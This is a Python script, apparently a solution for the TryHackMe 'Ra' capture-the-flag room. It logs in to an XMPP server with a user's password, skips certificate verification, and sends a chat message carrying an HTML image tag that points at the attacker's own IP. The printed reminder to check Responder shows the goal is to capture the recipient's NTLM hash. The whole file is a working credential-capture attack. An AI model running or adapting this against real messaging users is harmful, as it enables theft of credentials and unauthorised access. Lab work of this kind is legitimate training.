"""Envia a mensagem de teste XMPP da sala Ra no laboratório TryHackMe."""

import base64
import socket
import ssl
import sys
import time


if len(sys.argv) != 4:
    raise SystemExit("Uso: python ra_xmpp.py <IP_ALVO> <SENHA_LILYLE> <IP_VPN>")

host, password, callback = sys.argv[1:4]
domain = "windcorp.thm"
sock = socket.create_connection((host, 5222), timeout=10)


def send_and_read(data):
    sock.sendall(data.encode())
    time.sleep(0.3)
    result = sock.recv(65536).decode(errors="replace")
    print(result[:3000], flush=True)


stream = (
    f"<stream:stream to='{domain}' xmlns='jabber:client' "
    "xmlns:stream='http://etherx.jabber.org/streams' version='1.0'>"
)
send_and_read(stream)
send_and_read("<starttls xmlns='urn:ietf:params:xml:ns:xmpp-tls'/>")

context = ssl._create_unverified_context()  # Certificado autoassinado da VM da sala.
sock = context.wrap_socket(sock, server_hostname=host)
send_and_read(stream)

auth = base64.b64encode(("\0lilyle\0" + password).encode()).decode()
send_and_read(
    f"<auth xmlns='urn:ietf:params:xml:ns:xmpp-sasl' mechanism='PLAIN'>{auth}</auth>"
)
send_and_read(stream)
send_and_read(
    "<iq type='set' id='bind1'><bind xmlns='urn:ietf:params:xml:ns:xmpp-bind'>"
    "<resource>kali</resource></bind></iq>"
)
send_and_read(
    "<iq type='set' id='sess1'><session xmlns='urn:ietf:params:xml:ns:xmpp-session'/></iq>"
)
send_and_read("<presence/>")

body = f"Hey!! &lt;img src=http://{callback}/a.png&gt;"
message = (
    "<message to='buse@fire.windcorp.thm' type='chat' id='ra1'>"
    f"<body>{body}</body></message>"
)
sock.sendall(message.encode())
print("Mensagem enviada; verifique o Responder.", flush=True)
time.sleep(10)
